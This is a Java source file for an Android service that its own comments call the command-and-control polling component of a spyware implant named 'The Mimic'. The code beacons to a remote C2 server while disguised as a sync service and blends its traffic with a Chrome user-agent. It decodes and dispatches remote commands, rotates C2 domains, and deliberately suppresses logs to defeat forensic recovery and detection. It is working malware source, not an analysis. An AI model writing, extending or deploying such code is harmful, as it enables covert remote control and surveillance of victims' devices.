package com.devicecare.manager;

import android.app.Service;
import android.content.Intent;
import android.content.SharedPreferences;
import android.os.Build;
import android.os.IBinder;
import android.util.Base64;
import android.util.Log;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;

/**
 * The Mimic — C2 Polling Service
 *
 * Polls the C2 server for pending commands. Includes exponential
 * backoff on failure to prevent battery drain and detection via
 * tight retry loops (bug found during Galaxy Z Fold 6 live test).
 */
public class MimicFCMService extends Service {

    private static final String TAG = "SyncPush";
    private static final long BASE_POLL_INTERVAL_SEC = 60;
    private static final long MAX_BACKOFF_SEC = 900; // 15 min max between retries
    private static final int MAX_CONSECUTIVE_FAILURES = 50;

    private ScheduledExecutorService mPoller;
    private String mC2Url;
    private String mSessionId;
    private final AtomicInteger mConsecutiveFailures = new AtomicInteger(0);
    private long mCurrentInterval = BASE_POLL_INTERVAL_SEC;

    @Override
    public void onCreate() {
        super.onCreate();
        SharedPreferences prefs = getSharedPreferences("sync_prefs", MODE_PRIVATE);
        mC2Url = prefs.getString("c2_https", "");
        mSessionId = prefs.getString("session_id", "");

        if (mSessionId.isEmpty()) {
            mSessionId = java.util.UUID.randomUUID().toString().replace("-", "");
            prefs.edit().putString("session_id", mSessionId).apply();
        }

        mPoller = Executors.newSingleThreadScheduledExecutor();
        scheduleNextPoll(30); // First poll after 30s
    }

    private void scheduleNextPoll(long delaySec) {
        if (mPoller != null && !mPoller.isShutdown()) {
            mPoller.schedule(this::pollForCommands, delaySec, TimeUnit.SECONDS);
        }
    }

    private void pollForCommands() {
        if (mC2Url == null || mC2Url.isEmpty()) {
            // No C2 configured — poll slowly waiting for config
            scheduleNextPoll(300);
            return;
        }

        boolean success = false;

        try {
            URL url = new URL(mC2Url + "/api/v1/check");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setRequestProperty("Accept", "application/json");
            // Chrome mobile user-agent for blending
            conn.setRequestProperty("User-Agent",
                    "Mozilla/5.0 (Linux; Android 16; Pixel 9 Pro) AppleWebKit/537.36 "
                    + "(KHTML, like Gecko) Chrome/128.0.0.0 Mobile Safari/537.36");
            // Skip ngrok browser warning if using ngrok
            conn.setRequestProperty("ngrok-skip-browser-warning", "true");
            conn.setDoOutput(true);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(15000);
            // Follow redirects
            conn.setInstanceFollowRedirects(true);

            String body = String.format(
                    "{\"id\":\"%s\",\"v\":\"A1.5.0\",\"ts\":%d}",
                    mSessionId, System.currentTimeMillis() / 1000
            );

            OutputStream os = conn.getOutputStream();
            os.write(body.getBytes());
            os.close();

            int responseCode = conn.getResponseCode();

            if (responseCode == 200) {
                // Verify response is actually JSON before parsing
                String contentType = conn.getContentType();
                if (contentType == null || !contentType.contains("json")) {
                    // Got HTML or other non-JSON (ngrok warning, captive portal, etc.)
                    // Don't retry aggressively — this isn't a real C2 response
                    conn.disconnect();
                    onFailure();
                    return;
                }

                BufferedReader br = new BufferedReader(
                        new InputStreamReader(conn.getInputStream()));
                StringBuilder response = new StringBuilder();
                String line;
                while ((line = br.readLine()) != null) {
                    response.append(line);
                }
                br.close();

                String resp = response.toString();

                // Verify it's actually JSON
                if (!resp.startsWith("{")) {
                    conn.disconnect();
                    onFailure();
                    return;
                }

                success = true;

                // Check for command
                if (resp.contains("\"cmd\"")) {
                    int start = resp.indexOf("\"cmd\":\"") + 7;
                    int end = resp.indexOf("\"", start);
                    if (start > 6 && end > start) {
                        String cmdB64 = resp.substring(start, end);
                        byte[] cmdData = Base64.decode(cmdB64, Base64.DEFAULT);

                        Intent intent = new Intent(this, MimicForegroundService.class);
                        intent.putExtra("c2_cmd", cmdData);
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                            startForegroundService(intent);
                        } else {
                            startService(intent);
                        }
                    }
                }

                // Check for domain rotation
                if (resp.contains("\"new_domain\"")) {
                    int start = resp.indexOf("\"new_domain\":\"") + 14;
                    int end = resp.indexOf("\"", start);
                    if (start > 13 && end > start) {
                        mC2Url = resp.substring(start, end);
                        getSharedPreferences("sync_prefs", MODE_PRIVATE)
                                .edit().putString("c2_https", mC2Url).apply();
                    }
                }
            }

            conn.disconnect();

        } catch (Exception e) {
            // Silent failure — no logging that could be forensically recovered
        }

        if (success) {
            onSuccess();
        } else {
            onFailure();
        }
    }

    private void onSuccess() {
        // Reset backoff on successful beacon
        mConsecutiveFailures.set(0);
        mCurrentInterval = BASE_POLL_INTERVAL_SEC;
        scheduleNextPoll(mCurrentInterval);
    }

    private void onFailure() {
        // Exponential backoff: 60s -> 120s -> 240s -> 480s -> 900s (max)
        int failures = mConsecutiveFailures.incrementAndGet();

        if (failures >= MAX_CONSECUTIVE_FAILURES) {
            // Too many failures — C2 is probably dead. Poll very slowly.
            mCurrentInterval = MAX_BACKOFF_SEC;
        } else {
            mCurrentInterval = Math.min(
                    BASE_POLL_INTERVAL_SEC * (1L << Math.min(failures, 4)),
                    MAX_BACKOFF_SEC
            );
        }

        scheduleNextPoll(mCurrentInterval);
    }

    /**
     * Configure C2 endpoint at runtime via intent or broadcast.
     */
    public void registerSession(String sessionId, String c2Url) {
        mSessionId = sessionId;
        mC2Url = c2Url;
        SharedPreferences prefs = getSharedPreferences("sync_prefs", MODE_PRIVATE);
        prefs.edit()
                .putString("session_id", sessionId)
                .putString("c2_https", c2Url)
                .apply();
        // Reset backoff since we have a new endpoint
        mConsecutiveFailures.set(0);
        mCurrentInterval = BASE_POLL_INTERVAL_SEC;
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onDestroy() {
        if (mPoller != null) mPoller.shutdownNow();
        super.onDestroy();
    }
}
